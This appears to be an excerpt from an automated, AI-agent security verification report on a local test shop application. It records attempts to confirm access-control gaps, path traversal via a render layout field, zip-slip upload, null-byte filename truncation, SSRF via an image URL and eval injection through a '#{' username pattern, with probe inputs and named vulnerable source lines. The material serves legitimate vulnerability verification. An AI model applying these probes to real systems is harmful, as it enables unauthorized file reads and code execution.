QA interpretation from review 2. Step 8 (open). No valid log filename could be obtained within allowed capabilities (directory listing out of scope, no file transport in source), so the access-control comparison could not be completed either way.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-127"></a>
<details>
<summary>T-127: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 6
  path: /api/Complaints
  hypothesis: Any logged-in user can read other users' complaints via GET /api/Complaints since it only checks login,
    no UserId filter.
```

**Test agent's explanation** (not proof)

```text
Access observed; technical QA left the expected restriction unresolved.
```

**Other observations** (not verified)

```text
Created complaints store UserId as null, meaning the app does not even associate complaints with their creator, compounding the lack of access control.
Own test record: created with POST /api/Complaints, declared in server.ts, a request outside this finding's file (VER-008).
Derived request: POST /api/Complaints, resolved from the source for the write the agent sends or names. Reason: server.ts:412 declares it; derived by the Verifier for the write the agent sends or names (VER-008)
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 7 (observed). account-1's POST created complaint id 2 with UserId:null, showing the app itself does not attribute the complaint to the creator's user id.
QA interpretation from review 1. Step 5 (observed). Source comment on the route registration states intent as 'GET allowed when logged in only', with no mention of per-user filtering, unlike adjacent Basket routes which explicitly add appendUserId().
QA interpretation from review 1. Step 10 (open). Whether the observed shared-list behavior constitutes a violation of an actually intended per-owner restriction, versus being the application's intended (if insecure-by-design) complaint listing, remains unresolved.
QA interpretation from review 2. Step 5 (observed). Source comment documents intended design: GET/POST permitted when logged in only, no ownership filter, unlike Baskets which explicitly applies appendUserId().
QA interpretation from review 2. Step 7 (open). Complaint created by account-1 stored with UserId:null, indicating no ownership linkage exists for complaints, undermining the assumed per-owner restriction.

The route comment at server.ts explicitly states intended design: 'Complaints: POST and GET allowed when logged in only.' Unlike Baskets, which adds appendUserId() to scope results per-user, Complaints has no such scoping. Also, account-1's created complaint (step 7) was stored with UserId:null, showing complaints aren't even linked to their creator. This contradicts treating per-owner access as the app's intended restriction and instead suggests a shared/visible-to-any-logged-in-user model by design.
Follow-up question: Given the route comment permits GET for any logged-in user with no ownership check, and complaints aren't linked to a UserId on creation, what evidence shows per-user ownership (vs. shared visibility) is the intended restriction for GET /api/Complaints?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-138"></a>
<details>
<summary>T-138: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /rest/admin/application-configuration
  hypothesis: Admin application-configuration route is reachable without authentication, equivalent to privileged
    access.
```

**Test agent's explanation** (not proof)

```text
Access observed; technical QA left the expected restriction unresolved.
```

**Other observations** (not verified)

```text
QA raised whether the config data is sensitive; the response contains frontend bootstrap settings (branding, feature toggles), but the finding is about missing authentication on an admin-designated route, not data sensitivity.
Experiment proof held: steps 2, 3, 4, 5, 6
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 5 (observed). Unauthenticated GET returns 200 with full config body containing only UI/branding/chatbot config fields, no secrets visible in excerpt.
QA interpretation from review 1. Step 2 (open). Admin-1 response body was withheld (compared in code only), so it is not independently confirmed that the admin response differs in sensitivity/content from the anonymous one beyond length.
QA interpretation from review 2. Step 5 (open). Unauthenticated response body shows only non-sensitive bootstrap/UI config (port, theme, logo, chatbot settings), not clearly privileged admin data, leaving the assumed authentication restriction unsupported by content.
QA interpretation from review 2. Step 6 (observed). A random adjacent /rest/admin/ path returns 500, showing the tested route is specifically registered and distinct from arbitrary paths, but does not itself establish that the route is meant to require authentication.

The restriction 'requires a signed-in account' was assumed by the Verifier, not declared. Step 5's own body excerpt shows the config is non-sensitive frontend bootstrap data (port, theme, logo, chatbot name, sample questions) consistent with pre-login UI rendering, not privileged admin-only data. The proof contrasts identical responses across roles but never shows the content is actually confidential or that any intended rule restricts it.
Follow-up question: Does the full response body contain any secret values (API keys, credentials, internal URLs) beyond UI/display settings that would justify treating this as a protected admin resource rather than public bootstrap config?

Architecture recon (df-015) classifies /rest/admin/application-configuration and /rest/admin/application-version alongside other routes explicitly treated as intentionally public pre-auth endpoints (/rest/captcha, /rest/continue-code, /rest/country-mapping) under 'unknown authentication', not as an authorization gap. This contradicts the assumed restriction and was not addressed in the rationale.
Follow-up question: Is there frontend code that calls this endpoint before sign-in (e.g., to render branding/chat widget on the landing page), indicating the route is intentionally public rather than a missing access check?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-129"></a>
<details>
<summary>T-129: test plan, the test agent's explanation, evidence review</summary>

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-131"></a>
<details>
<summary>T-131: test plan, the test agent's explanation, evidence review</summary>

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 3 (open). plan_test rejected a DELETE change method per tool schema (VER-014), so the only request named by this finding (DELETE /api/Feedbacks/:id) cannot be issued by the available proof forms; no access-control proof method in the contract covers a pure delete-by-id endpoint.
```

</details>

<a id="details-t-036"></a>
<details>
<summary>T-036: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The /dataerasure endpoint spreads req.body into res.render, with a naive substring blocklist on layout. Using an authenticated account, a path traversal payload in the layout field successfully read the operator-placed marker file outside the intended views directory, proving arbitrary file read via path traversal.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Needs-attention after 1 of 2 correction rounds and 2 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-036-data-erasure-render-options-built-from-request-http-1.png`, `evidence/T-036-data-erasure-render-options-built-from-request-http-2.png`.

```text
Repeated issues without improvement; correction loop stopped.

Open issues:
- T-036: The composed HTTP image's Response panel shows only status/headers (HTTP/1.1 200 OK, content-type) but omits the actual marker-file body that is the decisive proof of arbitrary file read.
- T-036: The recorded response excerpt contains '[marker-file]......' but this is not reproduced in the rendered panel/response text, so the sentence 'the answer holds the content of the operator's marker file' is not visually substantiated by what…
- T-036: The disclosure line states the excerpt and mark for step 2 are not faithful to the recorded answer, but the panel still presents the response as if the shown headers were complete, leaving a reader uncertain what was actually left out.
```

</details>

<a id="details-t-037"></a>
<details>
<summary>T-037: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The http_request tool only supports string-valued form fields; it has no capability to attach binary file content with a filename for multipart file uploads, and there is no tool to construct a zip archive with a crafted '../' entry name. Step 4 confirmed multer rejects a plain string value for the 'file' field (400 'File is not passed'), showing the endpoint requires an actual multipart file part that cannot be produced with available tools. Without the ability to upload a real zip containing a traversal entry, the exploit cannot be executed or disproven at runtime; this is a missing tool capability, not a negative result.
```

**Other observations** (not verified)

```text
Endpoint requires a genuine multipart file part (multer File object); the available http_request tool cannot construct binary multipart file content with a custom filename, so a crafted zip with a '../' entry cannot be sent.
Source confirms resolved path check at fileUpload.ts:33 only ensures the path is under the app root (path.resolve('.')), which would not block a '../' traversal staying within the repo tree, matching the finding's described weakness, but this was not exercised at runtime.
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 4 (open). Sending 'file' as a plain string form field produced 400 'File is not passed', confirming multer requires an actual multipart file part, not a string field; this does not establish that no file-capable mechanism exists in the test tooling.
QA interpretation from review 2. Step 4 (observed). A single string-valued 'file' form field was rejected by multer (400 File is not passed), confirming the endpoint requires an actual multipart file part.
QA interpretation from review 2. Step 1 (observed). Source confirms the containment check only requires the resolved path to be under cwd, and extraction is gated by utils.isChallengeEnabled(challenges.fileWriteChallenge), an unverified runtime prerequisite.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-105"></a>
<details>
<summary>T-105: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The finding requires sending a path parameter containing a URL-encoded null byte (%00 or %2500) within the /ftp/:file route. Both attempts to construct this request were refused by the tool as out-of-scope because encoded separators/null bytes in the path are disallowed by the request-scoping rules, independent of the finding's actual vulnerability. No alternative input location exists for this path parameter (the route only accepts :file as a URL path segment, not a query or body parameter), so the required test input cannot be delivered through the available tooling. No request reached the target that could prove or disprove the null-byte truncation behavior.
```

**Other observations** (not verified)

```text
Step 1: GET /ftp/verifier-marker.txt%2500.md refused as ambiguous encoded separator
Step 2: GET /ftp/verifier-marker.txt%00.md refused as ambiguous encoded separator
No other input location is available for the :file path parameter per the evidenced route definition
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 1 (observed). Request with %2500 null-byte sequence in the /ftp/:file path was refused by scope rules as an ambiguous/encoded separator, preventing delivery of the required input.
QA interpretation from review 1. Step 2 (observed). Retry with %00 encoding was likewise refused for the same reason, exhausting available attempts without reaching the sink.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-104"></a>
<details>
<summary>T-104: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
Source at routes/dataErasure.ts:104-107 shows req.body.layout passed through path.resolve and used in res.render with only a weak substring denylist (ftp, ctf.key, encryptionkeys), matching the finding's description. However, the test harness refused to send the proof POST request to the actual mounted route /dataerasure (server.ts:694) because only derive_request citing a read_source of the mounting file, or a request already recorded against that path, is accepted as evidence, and attempts to derive/request that exact path were rejected by the tool as lacking recorded evidence of a prior POST to it. The only POST actually executed landed on '/' (the site root, not the data erasure router), returning the normal index.html with marker_read false - it did not exercise the vulnerable code path at all. No http_request against the real /dataerasure endpoint with the traversal payload was permitted within the remaining budget (decisions and attempts exhausted), so no marker_read=true result was obtained and the vulnerability could not be exercised or disproven at runtime.
```

**Other observations** (not verified)

```text
routes/dataErasure.ts:104-107 contains an ineffective denylist (ftp, ctf.key, encryptionkeys) around path.resolve(req.body.layout), consistent with the reported path-traversal weakness, but this is a source observation, not runtime proof.
server.ts:694 mounts the dataErasure router at /dataerasure, but the tool chain blocked sending the traversal POST to that path citing missing recorded evidence, and the one executed POST to '/' did not hit the vulnerable handler.
Decision and retry budget was exhausted before a valid proof request to /dataerasure could be sent.
```

#### Technical QA

needs-attention. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 6 (open). POST to '/' returned normal index.html (marker_read false); this does not exercise the dataErasure router, so it neither confirms nor refutes the traversal sink.
QA interpretation from review 1. Step 10 (observed). search_source confirmed server.ts:694 mounts app.use('/dataerasure', dataErasure), establishing the real route path, but was not followed by the required read_source citation to derive a valid request.

The proof never reached the actual sink: derive_request attempts for POST /dataerasure were refused because they cited search_source (step 10) or a read_source of the handler itself (step 1), not a read_source of the mounting line in server.ts. The agent never called read_source on server.ts near line 694 to get a citable evidence step for the mount, despite search_source already locating it. The only executed POST hit '/' and returned static index.html (marker_read false), which does not exercise the vulnerable branch at routes/dataErasure.ts:107.
Follow-up question: Can you read_source server.ts around line 694 (app.use('/dataerasure', dataErasure)) to get a citable evidence step, then derive_request from that step for POST /dataerasure with the layout traversal payload, so the request reaches router.post('/') and its res.render sink?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-054"></a>
<details>
<summary>T-054 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
indicative, not proven: Two POSTs to /profile/image/url with imageUrl pointing at the Verifier listener returned 302 redirects but no callback_hit was recorded by either attempt. Follow-up checks of /profile and /rest/user/whoami show profileImage still set to the default 'assets/public/images/uploads/default.svg', not the uploads path (which would indicate a successful fetch+write) nor the literal marker URL (which the catch-block fallback would set on a failed fetch). This means neither code path in the handler visibly executed with our input, so we cannot confirm the server actually issued the outbound fetch to the attacker-controlled URL. Source review confirms the sink (fetch(url) at line 24) has no scheme/host/IP allowlist, consistent with the SSRF hypothesis, but runtime proof requires the out-of-band callback or a visible profileImage state change, neither of which occurred within the test budget. Earlier proof attempt was not accepted: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066)
```

**Other observations** (not verified)

```text
Source at routes/profileImageUrlUpload.ts:24 calls fetch(url) on req.body.imageUrl with no scheme/host/IP-range allowlist, matching the finding's described sink.
profileImage remained 'assets/public/images/uploads/default.svg' after both POSTs, indicating neither the success path (write to uploads/<id>.<ext>) nor the catch fallback (set to raw url) was observed for account-1.
No callback_hit was reported on the Verifier's listener for either attempt.
Prerequisite read: GET /profile, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /rest/user/whoami, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 1 (observed). POST with a callback URL as imageUrl returned 302 to /profile, consistent with the handler completing without throwing a visible error, but the out-of-band listener recorded no hit.
QA interpretation from review 1. Step 4 (open). A second attempt with a query suffix also produced no callback hit, leaving open whether egress is blocked, DNS/loopback fetch is disallowed in the runtime, or the request path diverged before the fetch call.
QA interpretation from review 2. Step 8 (open). GET /profile after the two SSRF attempts returns the HTML shell; does not itself reveal profileImage state, superseded by step 9's whoami check.
QA interpretation from review 2. Step 9 (observed). whoami shows profileImage is still 'assets/public/images/uploads/default.svg' after both callback attempts, meaning neither the success path nor the catch fallback was observed to have executed, leaving open whether the handler processed the imageUrl field at all.

whoami after both POSTs shows profileImage still equals default 'assets/public/images/uploads/default.svg' — neither the uploads path (success) nor the literal callback URL (catch-block fallback on fetch failure) appears. Reaching either outcome requires the code to enter the imageUrl!==undefined block and find a matching loggedInUser; if the field wasn't parsed into req.body or the cookie lookup failed, execution falls through to the same redirect with no DB update. The test cannot yet rule out the handler never processed the field at all.
Follow-up question: Can you submit a value guaranteed to trigger the catch-block fallback quickly (e.g. an invalid scheme like 'not-a-url') and re-check /rest/user/whoami for profileImage equal to that literal string, proving the code path executes and distinguishing 'fetch attempted and failed' from 'field never reached the handler'?
```

</details>
<details>
<summary>T-054 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

</details>
<details>
<summary>T-054: evidence review</summary>

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-046"></a>
<details>
<summary>T-046: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 9
  path: /profile
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
```

**Test agent's explanation** (not proof)

```text
Source shows an eval() sink reachable when username matches /#{(.*)}/ at routes/userProfile.ts:58-67, guarded by challenges.usernameXssChallenge config flag. The control-character probe showed a reproducible status difference (500 vs 200/302) for the #{ break vs balance control across two trials, consistent with the regex/substring path being exercised, but engine_error was reported false and a status change alone is not sufficient proof per the rules. Attempts to run an expression_template (#{7*6} or #{{{expression}}}) to obtain a fresh computed value were refused because the marker requirement (VER-014) could not be satisfied inside the single {{expression}} placeholder contract, and no alternative template form was accepted before the decision budget was exhausted. Without a returned computed arithmetic result or marker, the eval-injection cannot be confirmed as proven, though the underlying code path and the distinguishing status-code behavior are consistent with it being present and reachable.
```

**Other observations** (not verified)

```text
Status 500 was observed twice (steps 23 and 39) for username='vrffec9393e#{' and status 200 twice for the balanced counterpart 'vrffec9393e#' (steps 25, 41), suggesting the #{...} regex/eval path is reached but this alone is not proof of code execution per the stated rules.
The challenge flag usernameXssChallenge must be enabled in config for the eval() path to run at all (routes/userProfile.ts:57); this was not independently verified as active beyond the status-code behavior observed.
Experiment without proof: no syntax-breaking metacharacter raised a backend engine error; a generic failure or a validation message is not proof
Derived request: GET /profile, resolved from the source before the test. Reason: server.ts:704 registers it for a handler of routes/userProfile.ts
Derived request: POST /profile, resolved from the source for the plan that names it. Reason: server.ts:705 declares it; derived by the Verifier for the plan that names it (VER-008)
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 23 (observed). POST username='vrffec9393e#{' followed by GET /profile yielded 500, while the balance control '#{' alone and other metacharacter sets (${, {{, <%) yielded 200, reproduced across two trials (steps 23/39 vs 25/41), consistent with the eval() regex path at userProfile.ts:58-67 being exercised.
QA interpretation from review 1. Step 45 (open). Attempts to submit an expression_template (#{7*6}, #{vrffec9393e+(7*6)}, #{{{expression}}}) to obtain a computed arithmetic result confirming eval() execution were refused by the test harness due to the single-placeholder/marker (VER-014) constraint, leaving the arithmetic-evaluation confirmation unperformed.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-076"></a>
<details>
<summary>T-076: test plan, the test agent's explanation, evidence review</summary>

**Other observations** (not verified)

```text
Prerequisite read: GET /redirect, a request this finding's test needed but the assessment does not name (VER-047).
Derived request: POST /rest/memories, resolved from the source before the test. Reason: server.ts:342 registers it for a handler of lib/insecurity.ts
Derived request: GET /api/Users, resolved from the source before the test. Reason: server.ts:393 registers it for a handler of lib/insecurity.ts
Derived request: POST /api/Products, resolved from the source before the test. Reason: server.ts:399 registers it for a handler of lib/insecurity.ts
Derived request: POST /api/Challenges, resolved from the source before the test. Reason: server.ts:403 registers it for a handler of lib/insecurity.ts
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-081"></a>
<details>
<summary>T-081: test plan, the test agent's explanation, evidence review</summary>

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 1 (observed). Source confirms the unsanitized tag_name interpolation in the sed command, but the trigger is a GitHub release.published event on the source repo, not reachable via the target's HTTP surface (http://127.0.0.1:32768), and no GitHub API/release-creation capability is available to this verifier.
```

</details>
